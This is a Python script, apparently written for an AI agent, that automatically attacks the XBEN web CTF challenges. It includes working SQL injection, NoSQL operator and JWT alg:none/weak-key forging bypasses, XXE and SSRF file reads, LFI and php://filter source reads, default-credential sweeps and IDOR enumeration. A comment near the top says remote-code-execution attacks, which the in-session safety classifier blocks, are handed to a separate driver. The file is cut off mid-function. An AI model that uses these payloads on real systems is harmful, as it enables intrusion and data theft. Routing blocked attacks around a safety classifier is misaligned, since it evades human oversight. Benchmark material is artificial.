#!/usr/bin/env python3
"""XBEN batch auto-solver — a fast, benign FIRST-PASS over the XBEN web-CTF suite.

For each challenge it: mints a FRESH per-build flag, `docker compose build/up`s it, discovers the
published port, runs a battery of BENIGN HTTP capture probes, greps the response for the fresh flag,
then tears the challenge down. A capture is contamination-resistant by construction: the flag is minted
into THIS build and never written where the prober can read it off disk.

Capture classes (all HTTP-only, benign, read-only / auth-bypass — NO OS-command exec against the target):
  info-disclosure paths · default-credentials sweep · path-param + cookie-forge + wider IDOR ·
  SQLi auth-bypass · NoSQL operator auth-bypass · JWT auth-bypass (alg:none / weak-HS256 re-sign) ·
  GraphQL flag-field · in-band SSRF/XXE file read · LFI + php://filter source-read · open-redirect/CRLF.
The RCE family (command_injection/ssti/upload/deser) is DELIBERATELY skipped here — those need target
OS-exec and are handled by the `xben_run.py` engine driver (the ctf-solver mission).

Run (challenge repo is untrusted input — pass its path, use -I):
    python -I scripts/xben_autosolve.py /path/to/validation-benchmarks/benchmarks XBEN-058-24 XBEN-021-24
    python -I scripts/xben_autosolve.py /path/to/benchmarks --level 1 --http-only   # pick a subset

The pure helpers + the probe battery (driven against an in-process http.server via an injectable fetcher)
are unit-tested in scripts/tests/test_xben_autosolve.py without Docker / without real network.
"""
import argparse, base64, glob, hashlib, hmac, json, os, re, subprocess, sys, time, uuid

FLAG_RE = re.compile(r"FLAG\{[0-9a-fA-F]{32}\}")
ID_PARAM_RE = re.compile(r"\{[^}]*id[^}]*\}", re.I)
# classes whose capture needs target OS-exec (blocked by the in-session safety classifier) — the engine
# driver handles these; the benign HTTP prober skips them.
RCE_FAMILY = {"command_injection", "ssti", "arbitrary_file_upload", "insecure_deserialization"}

# ---- benign probe payload tables -----------------------------------------------------------------
FORM_CT = "application/x-www-form-urlencoded"
JSON_CT = "application/json"
XML_CT = "application/xml"

# common login endpoints + a compact built-in default-credential list (NOT a brute-force — one pass)
LOGIN_PATHS = ["/login", "/token", "/api/login", "/auth", "/signin", "/user/login", "/api/auth/login"]
CREDS = [("admin", "admin"), ("admin", "password"), ("admin", "admin123"), ("root", "root"),
         ("root", "toor"), ("test", "test"), ("guest", "guest"), ("user", "user"),
         ("administrator", "administrator"), ("demo", "demo"), ("admin", "")]
# authed-landing / flag-bearing paths to browse once a session is obtained
LANDING_PATHS = ["/", "/dashboard", "/admin", "/home", "/account", "/profile", "/me", "/api/me",
                 "/user", "/users", "/orders", "/flag", "/flags", "/secret", "/api/flag", "/api/admin"]

GQL_PATHS = ["/graphql", "/api/graphql", "/query", "/v1/graphql"]
SSRF_PARAMS = ["url", "uri", "target", "dest", "fetch", "callback", "next", "image", "proxy", "u", "link"]
SSRF_VALS = ["file:///flag", "file:///flag.txt", "http://127.0.0.1/flag", "http://localhost/flag"]
XXE_PATHS = ["/", "/xml", "/api/xml", "/upload", "/import", "/parse"]
REDIRECT_PARAMS = ["next", "url", "redirect", "return", "returnUrl", "return_url", "dest", "continue", "to", "r"]

LFI_PARAMS = ["file", "path", "page", "name", "template", "doc", "resource", "include", "filename"]
LFI_VALS = ["flag", "flag.txt", "/flag", "/flag.txt", "../flag", "../../flag.txt",
            "../../../../../../flag", "....//....//flag.txt"]
PHP_FILTER_NAMES = ["index", "config", "app", "flag", "settings"]   # php://filter source-read targets
FLAGPATH_RE = re.compile(r"""['"](/?[\w./-]*flag[\w./-]*)['"]""", re.I)

# a JWT (3 base64url segments, header starts with the b64url of `{"`)
JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*")
JWT_WEAK_SECRETS = ["secret", "password", "changeme", "key", "jwt", "admin", "123456", "secretkey"]
JWT_REPLAY_PATHS = ["/admin", "/dashboard", "/me", "/account", "/"]
JWT_COOKIE_NAMES = ["session", "token", "access_token"]
JWT_SEED_PATHS = ["/", "/login", "/me", "/api/me"]

SETCOOKIE_RE = re.compile(r"set-cookie:\s*([^;\r\n]+)", re.I)
LOCATION_RE = re.compile(r"^location:\s*(\S+)", re.I | re.M)
TOKEN_FIELD_RE = re.compile(r'"(?:access_token|token|jwt|id_token|auth|session)"\s*:\s*"([^"]+)"', re.I)


def run(cmd, cwd=None, timeout=180):
    try:
        p = subprocess.run(cmd, cwd=cwd, capture_output=True, text=True,
                           errors="replace", timeout=timeout)
        return p.returncode, p.stdout or "", p.stderr or ""
    except subprocess.TimeoutExpired:
        return 124, "", "timeout"
    except FileNotFoundError as e:
        return 127, "", str(e)


def curl(args, timeout=25):
    _, out, _ = run(["curl", "-s", "-m", "20", *args], timeout=timeout)
    return out


def compose(cwd, *args, timeout=240):
    return run(["docker", "compose", *args], cwd=cwd, timeout=timeout)


# --------------------------------------------------------------------------------------------------
# PURE helpers (no Docker / no network) -- unit-tested
# --------------------------------------------------------------------------------------------------
def first_service(compose_text):
    """First service name declared under `services:` in a compose file (pure)."""
    m = re.search(r"^services:\s*$", compose_text, re.M)
    if not m:
        return "app"
    for line in compose_text[m.end():].splitlines():
        mm = re.match(r"^  ([A-Za-z0-9_-]+):\s*$", line)
        if mm:
            return mm.group(1)
    return "app"


def openapi_path_list(openapi_json):
    """Parse a FastAPI/OpenAPI document body → list of paths (pure; tolerant of junk)."""
    try:
        d = json.loads(openapi_json)
        return list(d.get("paths", {}).keys())
    except Exception:
        return []


def cookie_token(set_cookie_value):
    """(name, raw-token) from a Set-Cookie value like `access_token="Bearer MQ=="` (pure)."""
    if not set_cookie_value or "=" not in set_cookie_value:
        return None, None
    name = set_cookie_value.split("=", 1)[0].strip()
    m = re.search(r'=\s*"?(?:Bearer\s+)?([A-Za-z0-9+/=]+)"?\s*$', set_cookie_value)
    return name, (m.group(1) if m else None)


def b64_small_int(raw):
    """If raw is base64 of a small decimal integer, return that int, else None (pure)."""
    if not raw:
        return None
    try:
        dec = base64.b64decode(raw + "==").decode(errors="ignore").strip()
    except Exception:
        return None
    return int(dec) if dec.isdigit() and len(dec) <= 6 else None


def set_cookie(resp):
    """First Set-Cookie value (name=token) from a `curl -i` response, or None (pure)."""
    m = SETCOOKIE_RE.search(resp or "")
    return m.group(1).strip() if m else None


def location(resp):
    """The Location header value from a `curl -i` response, or None (pure)."""
    m = LOCATION_RE.search(resp or "")
    return m.group(1).strip() if m else None


def _abs(base, loc):
    """Resolve a (possibly relative) Location against base → an absolute URL (pure)."""
    if re.match(r"^https?://", loc or "", re.I):
        return loc
    if (loc or "").startswith("/"):
        return base + loc
    return base + "/" + (loc or "").lstrip("/")


def _passwords_for(u):
    """Bounded default-password candidates to pair with a username (pure)."""
    return list(dict.fromkeys(["test", "admin", "password", u, "123456", "letmein", "changeme", ""]))


def b64u_decode(s):
    """base64url-decode str/bytes, padding-tolerant → bytes (pure)."""
    if isinstance(s, str):
        s = s.encode()
    return base64.urlsafe_b64decode(s + b"=" * (-len(s) % 4))


def b64u_encode(b):
    """base64url-encode bytes/str → unpadded str (pure)."""
    if isinstance(b, str):
        b = b.encode()
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def find_jwts(text):
    """All JWT-shaped tokens in text whose header b64url-decodes to a JSON object with an 'alg' (pure)."""
    out = []
    for tok in JWT_RE.findall(text or ""):
        try:
            hdr = json.loads(b64u_decode(tok.split(".", 1)[0]))
        except Exception:
            continue
        if isinstance(hdr, dict) and "alg" in hdr:
            out.append(tok)
    return out


def jwt_payload(token):
    """A JWT's claims dict (pure); {} on failure."""
    try:
        d = json.loads(b64u_decode(token.split(".")[1]))
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def jwt_sign(header, payload, secret=None):
    """Encode a JWT from header+payload (pure). alg 'none' → empty signature; 'HS256' → HMAC-SHA256
    over `header.payload` keyed by secret. Raises on any other alg."""
    h = b64u_encode(json.dumps(header, separators=(",", ":"), sort_keys=True).encode())
    p = b64u_encode(json.dumps(payload, separators=(",", ":"), sort_keys=True).encode())
    signing_input = f"{h}.{p}".encode()
    alg = str(header.get("alg", "none")).lower()
    if alg == "none":
        sig = ""
    elif alg == "hs256":
        key = secret.encode() if isinstance(secret, str) else (secret or b"")
        sig = b64u_encode(hmac.new(key, signing_input, hashlib.sha256).digest())
    else:
        raise ValueError(f"unsupported alg {alg!r}")
    return f"{h}.{p}.{sig}"


def jwt_verify_hs256(token, secret):
    """True iff token's HS256 signature verifies under secret (pure, constant-time compare)."""
    try:
        h, p, s = token.split(".")
    except ValueError:
        return False
    key = secret.encode() if isinstance(secret, str) else (secret or b"")
    want = b64u_encode(hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return hmac.compare_digest(want, s)


def jwt_tamper_claims(payload):
    """Admin-elevation variants of a claims dict (pure): role/isAdmin/admin/sub/user mutations."""
    base = dict(payload) if isinstance(payload, dict) else {}
    muts = ({"role": "admin"}, {"isAdmin": True}, {"admin": True},
            {"sub": "0"}, {"sub": "1"}, {"user": "admin"})
    out = []
    for mu in muts:
        d = dict(base)
        d.update(mu)
        out.append(d)
    return out


def body_token(resp):
    """A bearer/session token carried in a response — a JWT in the body/headers, else a token field."""
    js = find_jwts(resp or "")
    if js:
        return js[0]
    m = TOKEN_FIELD_RE.search(resp or "")
    return m.group(1) if m else None


def parse_robots(text):
    """Allow/Disallow paths from a robots.txt (pure)."""
    out = set()
    for line in (text or "").splitlines():
        m = re.match(r"\s*(?:Allow|Disallow)\s*:\s*(\S+)", line, re.I)
        if m and m.group(1).startswith("/"):
            out.add(m.group(1).split("?", 1)[0])
    return out


def parse_sitemap(text):
    """Path components of <loc> URLs in a sitemap.xml (pure)."""
    out = set()
    for loc in re.findall(r"<loc>\s*([^<]+?)\s*</loc>", text or "", re.I):
        if "//" in loc:
            rest = loc.split("//", 1)[1]
            p = "/" + rest.split("/", 1)[1] if "/" in rest else "/"
        else:
            p = loc
        if p.startswith("/"):
            out.add(p.split("?", 1)[0])
    return out


def parse_links(html):
    """Same-origin href paths from an HTML body (pure; drops schemes/anchors/queries)."""
    out = set()
    for h in re.findall(r"""href\s*=\s*["']([^"'#?\s]+)""", html or "", re.I):
        if h.startswith("/"):
            out.add(h.split("?", 1)[0])
        elif not re.match(r"^(?:https?:|//|mailto:|javascript:|tel:|data:)", h, re.I):
            out.add("/" + h.split("?", 1)[0].lstrip("/"))
    return out


def numeric_templates(paths):
    """For each concrete path with a numeric segment, an IDOR template with that segment → {id} (pure)."""
    out = set()
    for p in paths:
        if re.search(r"/\d+(?:/|$)", p):
            out.add(re.sub(r"/\d+(?=/|$)", "/{id}", p, count=1))
    return sorted(out)


DATA_ID_RE = re.compile(r'data-[\w-]*id[\w-]*\s*=\s*["\'](\d{1,12})["\']', re.I)
JSON_ID_RE = re.compile(r'["\'][\w]*(?:^|_)?id["\']\s*:\s*(\d{1,12})', re.I)
JS_URLCONCAT_RE = re.compile(r'''["'](/[\w./-]*?)["']\s*\+\s*[\w.$]+\s*\+\s*["'](/[\w./-]*?)["']''')


def harvest_ids(html):
    """Numeric ids a page exposes OUTSIDE hrefs — `data-order-id="300123"` attributes and inline-JSON
    id fields (`"order_id": 300401`). Modern apps carry object ids in data-* attrs / JSON and build the
    URL in JavaScript, so href-only link parsing never sees them. Pure."""
    ids = set()
    for m in DATA_ID_RE.finditer(html or ""):
        ids.add(int(m.group(1)))
    for m in JSON_ID_RE.finditer(html or ""):
        ids.add(int(m.group(1)))
    return ids


def js_url_templates(html):
    """IDOR templates from JS string-concatenation URL building, e.g. `'/order/' + orderId + '/receipt'`
    → `/order/{id}/receipt`. These endpoints appear in no href. Pure."""
    out = set()
    for pre, post in JS_URLCONCAT_RE.findall(html or ""):
        t = ("/" + pre.strip("/") + "/{id}/" + post.strip("/")).replace("//", "/").rstrip("/")
        if "{id}" in t:
            out.add(t)
    return out


def idor_candidates(observed, span_cap=500, window=24, limit=1400):
    """IDOR id candidates to fuzz: the small 0..24 range, the OBSERVED ids, their close neighbors, and
    the bounded RANGE the observed ids span (the "fuzz with similar values" pattern — a flag object
    usually sits among the ids a logged-in user can already see). Bounded to `limit` total. Pure."""
    cand = list(range(0, 25))
    obs = sorted(set(int(i) for i in observed if int(i) >= 0))
    if obs:
        lo, hi = obs[0], obs[-1]
        for v in obs:
            cand += [v - 2, v - 1, v, v + 1, v + 2]
        if hi - lo <= span_cap:
            cand += list(range(lo, hi + 1))
        else:
            for v in obs:                      # span too wide — fuzz a window around each observed id
                cand += list(range(v - window, v + window + 1))
    out, seen = [], set()
    for i in cand:
        if i >= 0 and i not in seen:
            seen.add(i)
            out.append(i)
            if len(out) >= limit:
                break
    return out


def name_hints(cid):
    """Lowercased alnum tokens of a challenge id — weak-secret candidates ('the app name')."""
    return [t.lower() for t in re.split(r"[^A-Za-z0-9]+", cid or "") if t]


def _cap(txt, flag, method):
    """(flag, method) iff the exact minted flag literally appears in txt, else (None, None)."""
    return (flag, method) if (txt and flag in txt) else (None, None)


# --------------------------------------------------------------------------------------------------
# HTTP request builders — every network call goes through the injectable `fetch` (default: real curl).
# fetch has curl()'s signature: fetch(arg_list, timeout=...) -> response text. In tests a fetcher that
# drives an in-process http.server is substituted; in production fetch IS curl (byte-identical path).
# --------------------------------------------------------------------------------------------------
def _get(fetch, url, cookie=None, token=None, incl=False):
    args = (["-i"] if incl else [])
    if cookie:
        args += ["--cookie", cookie]
    if token:
        args += ["-H", f"Authorization: Bearer {token}"]
    args.append(url)
    return fetch(args)


def _post(fetch, url, body, ctype, incl=False, cookie=None, token=None, follow=False):
    args = (["-i"] if incl else [])
    if follow:
        args.append("-L")
    args += ["-X", "POST", url, "-H", f"Content-Type: {ctype}", "--data", body]
    if cookie:
        args += ["--cookie", cookie]
    if token:
        args += ["-H", f"Authorization: Bearer {token}"]
    return fetch(args)


def _browse_authed(fetch, base, flag, cookie, token, idpaths, note):
    """With a freshly-obtained session, hunt the flag across authed pages: browse landing + known
    id-paths, follow ONE hop into index-like pages (orders/users/…), then IDOR-enumerate every numeric
    template found — including links only visible once logged in (e.g. /order/<id>/receipt), which a
    pre-login path discovery never sees. Bounded."""
    g = lambda p: _get(fetch, base + p, cookie=cookie, token=token)
    frontier = list(dict.fromkeys(LANDING_PATHS + [p for p in idpaths if "{" not in p]))
    seen = set(frontier)
    links, obs_ids, js_tmpls = set(), set(), set()
    for _hop in range(2):
        nxt = []
        for p in frontier[:40]:
            body = g(p)
            c = _cap(body, flag, f"authed:{note}:{p}")
            if c[0]:
                return c
            obs_ids |= harvest_ids(body or "")          # data-*-id attrs + inline-JSON ids
            js_tmpls |= js_url_templates(body or "")    # JS-concatenated IDOR URLs (no href)
            for l in parse_links(body or ""):
                links.add(l)
                if l not in seen and re.search(
                        r"/(orders?|receipts?|items?|users?|accounts?|invoices?|transactions?|history|records?|profiles?|documents?)\b",
                        l, re.I):
                    seen.add(l)
                    nxt.append(l)
        frontier = nxt
        if not frontier:
            break
    templates = set(p for p in idpaths if "{" in p) | set(numeric_templates(links | seen)) | js_tmpls
    cand = idor_candidates(obs_ids)                      # observed-id range + neighbors, not blind 0..25
    for p in sorted(templates):
        tmpl = re.sub(r"\{[^}]+\}", "{}", p)
        for i in cand:
            c = _cap(g(tmpl.format(i)), flag, f"authed-idor:{note}:{p}={i}")
            if c[0]:
                return c
    return None, None


# --------------------------------------------------------------------------------------------------
# Per-class benign capture probes. Each returns (flag, method) on a hit, else (None, None).
# --------------------------------------------------------------------------------------------------
def _seed_paths(fetch, base):
    """Non-OpenAPI apps: harvest extra GET paths from robots.txt / sitemap.xml / "/" hrefs."""
    paths = set()
    try:
        paths |= parse_robots(fetch([f"{base}/robots.txt"]))
        paths |= parse_sitemap(fetch([f"{base}/sitemap.xml"]))
        paths |= parse_links(fetch([f"{base}/"]))
    except Exception:
        pass
    return sorted(p for p in paths if p.startswith("/"))[:40]


def _probe_info(fetch, base, flag):
    for path in ("/", "/flag", "/flag.txt", "/robots.txt", "/.env", "/config", "/admin",
                 "/backup", "/debug", "/api", "/.git/config", "/static/flag.txt"):
        c = _cap(fetch([f"{base}{path}"]), flag, f"info:{path}")
        if c[0]:
            return c
    return None, None


def _probe_default_creds(fetch, base, flag, idpaths):
    """default-credentials sweep across common login endpoints, in BOTH form-encoded and JSON bodies;
    on login success (Set-Cookie OR token in body) browse the authed landing + id-paths for the flag."""
    for lp in LOGIN_PATHS:
        for u, p in CREDS:
            for body, ct in ((f"username={u}&password={p}", FORM_CT),
                             (json.dumps({"username": u, "password": p}), JSON_CT)):
                resp = _post(fetch, base + lp, body, ct, incl=True)
                c = _cap(resp, flag, f"default-creds:{lp}:{u}/{p or '-'}")
                if c[0]:
                    return c
                ck, tok = set_cookie(resp), body_token(resp)
                if ck or tok:
                    c = _browse_authed(fetch, base, flag, ck, tok, idpaths, f"creds:{lp}:{u}")
                    if c[0]:
                        return c
    return None, None


def _probe_twostep_login(fetch, base, flag, idpaths, hints=()):
    """Two-step username→password login, then authed IDOR browse. Covers the common Flask pattern
    'POST username to /, redirect to /password/<user>, POST password there' — a single-POST creds
    sweep sends username+password together and never traverses it. GATED on actually observing the
    username→password redirect, so it adds ~one request to apps that don't have it."""
    users = list(dict.fromkeys([u for u, _ in CREDS] + [h for h in hints if h and h.isalnum()]))
    for fp in ("/", "/login", "/user/login", "/signin", "/account/login"):
        loc = location(_post(fetch, base + fp, "username=test", FORM_CT, incl=True))
        if not (loc and re.search(r"pass|pwd|verify|credential|step|otp|2fa", loc, re.I)):
            continue
        for u in users:
            r1 = _post(fetch, base + fp, "username=" + u, FORM_CT, incl=True)
            loc1, ck1 = location(r1), set_cookie(r1)
            ppages = list(dict.fromkeys(([_abs(base, loc1)] if loc1 else []) + [base + "/password/" + u]))
            for pp in ppages:
                for pw in _passwords_for(u):
                    r2 = _post(fetch, pp, "password=" + pw, FORM_CT, incl=True, cookie=ck1)
                    c = _cap(r2, flag, f"2step-login:{u}/{pw or '-'}")
                    if c[0]:
                        return c
                    ck = set_cookie(r2) or ck1
                    if ck:
                        c = _browse_authed(fetch, base, flag, ck, None, idpaths, f"2step:{u}")
                        if c[0]:
                            return c
        return None, None  # the pattern matched on this first-path; don't retry the others
    return None, None


def _probe_idor(fetch, base, flag, idpaths, cookie):
    """path-param IDOR over a wider bounded id-space (0..60 + string ids), cookie-forge IDOR
    (token == base64(id)), and list-endpoint id harvesting. Benign, bounded, read-only."""
    ckargs = (["--cookie", cookie] if cookie else [])
    id_templates = [(p, re.sub(r"\{[^}]+\}", "{}", p)) for p in idpaths if "{" in p]

    for p, tmpl in id_templates:
        for i in list(range(0, 61)) + ["admin", "1", "2", "0"]:
            c = _cap(fetch([*ckargs, base + tmpl.format(i)]), flag, f"idor-path:{p}={i}")
            if c[0]:
                return c

    # harvest ids a list endpoint hands us, then enumerate them through the id-templates
    for p in [q for q in idpaths if "{" not in q]:
        resp = fetch([*ckargs, base + p])
        ids = sorted({int(x) for x in re.findall(r'"id"\s*:\s*(\d{1,6})', resp or "")})[:40]
        for i in ids:
            for _, tmpl in id_templates:
                c = _cap(fetch([*ckargs, base + tmpl.format(i)]), flag, f"idor-list:{tmpl}={i}")
                if c[0]:
                    return c

    # cookie-forge: a cookie carrying base64(small-int) → forge the neighbour ids
    name, raw = cookie_token(cookie)
    if name and b64_small_int(raw) is not None and id_templates:
        for p, tmpl in id_templates:
            for i in range(0, 61):
                forged = base64.b64encode(str(i).encode()).decode()
                c = _cap(fetch(["--cookie", f'{name}="Bearer {forged}"', base + tmpl.format(i)]),
                         flag, f"idor-cookie:{p}={i}")
                if c[0]:
                    return c
    return None, None


def _probe_sqli(fetch, base, flag, idpaths):
    """benign SQLi auth-bypass on /token; on a granted session, browse for the flag."""
    for inj in ("admin'-- -", "' OR '1'='1'-- -", "admin' OR 1=1-- -"):
        out = fetch(["-i", "-L", "-X", "POST", f"{base}/token",
                     "--form-string", f"username={inj}", "--form-string", "password=x"])
        c = _cap(out, flag, "sqli-auth-bypass")
        if c[0]:
            return c
        ck = set_cookie(out)
        if ck:
            for p in ([q for q in idpaths if "{" in q] or ["/company/1/jobs"]):
                tmpl = re.sub(r"\{[^}]+\}", "{}", p) if "{" in p else p
                for i in range(0, 6):
                    url = base + (tmpl.format(i) if "{}" in tmpl else tmpl)
                    c = _cap(fetch(["--cookie", ck, url]), flag, "sqli-then-browse")
                    if c[0]:
                        return c
    return None, None


def _probe_nosql(fetch, base, flag, idpaths):
    """NoSQL operator-injection auth-bypass on the login endpoints (JSON $ne/$gt + form username[$ne])."""
    bodies = ((json.dumps({"username": {"$ne": None}, "password": {"$ne": None}}), JSON_CT),
              (json.dumps({"username": {"$gt": ""}, "password": {"$gt": ""}}), JSON_CT),
              ("username[$ne]=1&password[$ne]=1", FORM_CT))
    for lp in LOGIN_PATHS:
        for body, ct in bodies:
            resp = _post(fetch, base + lp, body, ct, incl=True)
            c = _cap(resp, flag, f"nosql:{lp}")
            if c[0]:
                return c
            ck, tok = set_cookie(resp), body_token(resp)
            if ck or tok:
                c = _browse_authed(fetch, base, flag, ck, tok, idpaths, f"nosql:{lp}")
                if c[0]:
                    return c
    return None, None


def _probe_jwt(fetch, base, flag, seed_resps, hints):
    """JWT auth-bypass: lift any JWT the app issued, forge an admin variant via alg:none (empty sig) or
    a recovered weak HS256 key, then replay via Authorization/cookie and browse for the flag."""
    tokens, seen = [], set()
    for r in seed_resps:
        for t in find_jwts(r or ""):
            if t not in seen:
                seen.add(t)
                tokens.append(t)
    if not tokens:
        return None, None

    secrets = JWT_WEAK_SECRETS + [h for h in hints if h]
    forged = []
    for tok in tokens:
        variants = jwt_tamper_claims(jwt_payload(tok))
        for claims in variants:                                   # alg:none — drop the signature check
            forged.append(jwt_sign({"alg": "none", "typ": "JWT"}, claims))
        for sec in secrets:                                        # weak HS256 — only if the key verifies
            if jwt_verify_hs256(tok, sec):
                for claims in variants:
                    forged.append(jwt_sign({"alg": "HS256", "typ": "JWT"}, claims, sec))
                break

    for ft in forged:
        for p in JWT_REPLAY_PATHS:
            c = _cap(_get(fetch, base + p, token=ft), flag, f"jwt:auth:{p}")
            if c[0]:
                return c
            for cn in JWT_COOKIE_NAMES:
                c = _cap(_get(fetch, base + p, cookie=f"{cn}={ft}"), flag, f"jwt:cookie:{cn}:{p}")
                if c[0]:
                    return c
    return None, None


def _probe_graphql(fetch, base, flag):
    """GraphQL: introspect; if a schema answers, query obvious flag-bearing fields/ids."""
    queries = ["{flag}", "{flags}", "{users{flag}}", "{user(id:1){flag}}", "{user(id:0){flag}}",
               "{me{flag}}", "{secret}", "{admin{flag}}"]
    introspect = json.dumps({"query": "query{__schema{types{name}}}"})
    for gp in GQL_PATHS:
        schema = _post(fetch, base + gp, introspect, JSON_CT)
        if not schema or not re.search(r'"data"|__schema|"errors"', schema):
            continue                                              # endpoint absent / not a GraphQL server
        for q in queries:
            c = _cap(_post(fetch, base + gp, json.dumps({"query": q}), JSON_CT), flag, f"graphql:{gp}:{q}")
            if c[0]:
                return c
        for i in range(0, 11):
            q = "{user(id:%d){flag}}" % i
            c = _cap(_post(fetch, base + gp, json.dumps({"query": q}), JSON_CT), flag, f"graphql:{gp}:#{i}")
            if c[0]:
                return c
    return None, None


def _probe_ssrf(fetch, base, flag, getpaths):
    """in-band SSRF (a URL param the server fetches) + one in-band XXE external-entity read. IN-BAND ONLY."""
    for gp in getpaths:
        for par in SSRF_PARAMS:
            for v in SSRF_VALS:
                c = _cap(_get(fetch, f"{base}{gp}?{par}={v}"), flag, f"ssrf:{gp}?{par}={v}")
                if c[0]:
                    return c
    benign_xml = '<?xml version="1.0"?><data>x</data>'
    xxe = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///flag">]><r>&x;</r>')
    for ep in XXE_PATHS:
        head = _post(fetch, base + ep, benign_xml, XML_CT, incl=True)
        if head and " 200" in head.split("\r\n", 1)[0]:          # endpoint accepts XML
            c = _cap(_post(fetch, base + ep, xxe, XML_CT), flag, f"xxe:{ep}")
            if c[0]:
                return c
    return None, None


def _probe_lfi(fetch, base, flag, getpaths):
    """LFI / path-traversal + php://filter source-read: decode base64 source, grep the flag, and follow
    a hard-coded flag path leaked by the source."""
    vals = LFI_VALS + [f"php://filter/convert.base64-encode/resource={n}" for n in PHP_FILTER_NAMES]
    for gp in getpaths[:6]:
        for par in LFI_PARAMS:
            for v in vals:
                out = fetch([f"{base}{gp}?{par}={v}"])
                c = _cap(out, flag, f"lfi:{gp}?{par}={v}")
                if c[0]:
                    return c
                for b64 in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", out or ""):
                    try:
                        dec = base64.b64decode(b64).decode(errors="ignore")
                    except Exception:
                        continue
                    if flag in dec:
                        return flag, f"lfi-b64:{gp}?{par}={v}"
                    for fp in list({m for m in FLAGPATH_RE.findall(dec)})[:4]:
                        url = fp if fp.startswith("/") else "/" + fp
                        c = _cap(fetch([f"{base}{url}"]), flag, f"lfi-src-path:{url}")
                        if c[0]:
                            return c
    return None, None


def _probe_redirect(fetch, base, flag, getpaths):
    """open-redirect / CRLF flag-leak: cheap add — check the Location header + body on redirect params."""
    for gp in getpaths:
        for par in REDIRECT_PARAMS:
            for v in ("/flag", "http://127.0.0.1/flag", "//127.0.0.1/flag"):
                c = _cap(_get(fetch, f"{base}{gp}?{par}={v}", incl=True), flag, f"redirect:{gp}?{par}={v}")
                if c[0]:
                    return c
    return None, None


def probe(base, flag, fetch=curl, hints=()):
    """Battery of benign HTTP capture probes against `base`. Returns (captured_flag|None, method).
    All target HTTP goes through `fetch` (default = real curl); a test substitutes an in-process fetcher.
    A capture == the exact minted `flag` literally appears in a fetched response (grep; never fabricated)."""
    # P0 — info-disclosure / flag-at-a-path
    c = _probe_info(fetch, base, flag)
    if c[0]:
        return c

    # discover GET paths (OpenAPI + robots/sitemap/href seed) → feed IDOR / LFI / SSRF / redirect
    openapi = fetch([f"{base}/openapi.json"])
    all_paths = list(dict.fromkeys(openapi_path_list(openapi) + _seed_paths(fetch, base)))
    getpaths = ([p for p in all_paths if "{" not in p] or ["/"])
    idpaths = list(dict.fromkeys([p for p in all_paths if ID_PARAM_RE.search(p)] + numeric_templates(all_paths)))

    # existing /token login (demo/admin) → a session cookie for the IDOR / SQLi browse
    cookie, login_resp = "", ""
    for u, p in (("demo", "demo"), ("admin", "admin"), ("admin", "password")):
        out = fetch(["-i", "-X", "POST", f"{base}/token",
                     "--form-string", f"username={u}", "--form-string", f"password={p}"])
        ck = set_cookie(out)
        if ck:
            cookie, login_resp = ck, out
            break
    c = _cap(login_resp, flag, "login-response")
    if c[0]:
        return c

    # seed responses that may carry a JWT to forge (login + likely token-issuing endpoints)
    jwt_seeds = [login_resp] + [_get(fetch, base + sp, incl=True) for sp in JWT_SEED_PATHS]

    for sub in (
        lambda: _probe_default_creds(fetch, base, flag, idpaths),          # 1 default credentials
        lambda: _probe_twostep_login(fetch, base, flag, idpaths, hints),   #   2-step form login → IDOR
        lambda: _probe_idor(fetch, base, flag, idpaths, cookie),           # 7 wider IDOR + cookie-forge
        lambda: _probe_sqli(fetch, base, flag, idpaths),                   #   SQLi auth-bypass
        lambda: _probe_nosql(fetch, base, flag, idpaths),                  # 3 NoSQL auth-bypass
        lambda: _probe_jwt(fetch, base, flag, jwt_seeds, hints),           # 2 JWT auth-bypass
        lambda: _probe_graphql(fetch, base, flag),                         # 5 GraphQL
        lambda: _probe_ssrf(fetch, base, flag, getpaths),                  # 4 SSRF / XXE in-band
        lambda: _probe_lfi(fetch, base, flag, getpaths),                   # 6 LFI + php://filter
        lambda: _probe_redirect(fetch, base, flag, getpaths),              # 8 open-redirect / CRLF
    ):
        c = sub()
        if c[0]:
            return c
    return None, None


# --------------------------------------------------------------------------------------------------
# Docker lifecycle (operator-gated; exercised by the operator, not CI)
# --------------------------------------------------------------------------------------------------
def port_from_ps(ps_output):
    """Host port publishing container port 80, parsed from `docker compose ps --format json`
    (NDJSON: one JSON object per container line). Returns the PublishedPort whose TargetPort is
    80 (the web target), else the first published port, else None. Service-name-AGNOSTIC — the old
    code probed a hardcoded service-name list (app/web/nginx/php/frontend) and missed every XBEN
    challenge whose web service has a descriptive name (e.g. `idor_broken_authz_trading_platform`),
    scoring them a false `up-failed`. Pure."""
    primary, first = None, None
    for line in (ps_output or "").splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            c = json.loads(line)
        except Exception:
            continue
        for pub in c.get("Publishers", []) or []:
            published = pub.get("PublishedPort")
            if not published:
                continue
            if pub.get("TargetPort") == 80:
                primary = str(published)
            elif first is None:
                first = str(published)
    return primary or first


def get_port(cwd, svc=None):
    """Resolve the published host port for the web target. Parses `compose ps --format json`
    (any service name); falls back to the old service-name probe only if that yields nothing."""
    _, out, _ = compose(cwd, "ps", "--format", "json", timeout=20)
    port = port_from_ps(out)
    if port:
        return port
    for s in ([svc] if svc else []) + ["app", "web", "nginx", "php", "frontend"]:
        _, out, _ = compose(cwd, "port", s, "80", timeout=20)
        m = re.search(r":(\d+)\s*$", out.strip())
        if m:
            return m.group(1)
    return None


def solve_one(bench_dir, cid):
    cwd = os.path.join(bench_dir, cid)
    if not os.path.isdir(cwd):
        return {"id": cid, "status": "missing"}
    flag = "FLAG{%s}" % uuid.uuid4().hex
    rc, _, err = compose(cwd, "build", "--build-arg", f"FLAG={flag}", "--build-arg", f"flag={flag}", timeout=900)
    if rc != 0:
        compose(cwd, "down", "-v", timeout=60)
        return {"id": cid, "status": "build-failed", "err": err[-160:]}
    try:
        with open(os.path.join(cwd, "docker-compose.yml")) as fh:
            svc = first_service(fh.read())
    except Exception:
        svc = "app"
    _, _, err = compose(cwd, "up", "-d", "--wait", timeout=220)
    port = get_port(cwd, svc)
    if not port:
        compose(cwd, "down", "-v", timeout=60)
        return {"id": cid, "status": "up-failed", "err": err[-160:]}
    time.sleep(2)
    try:
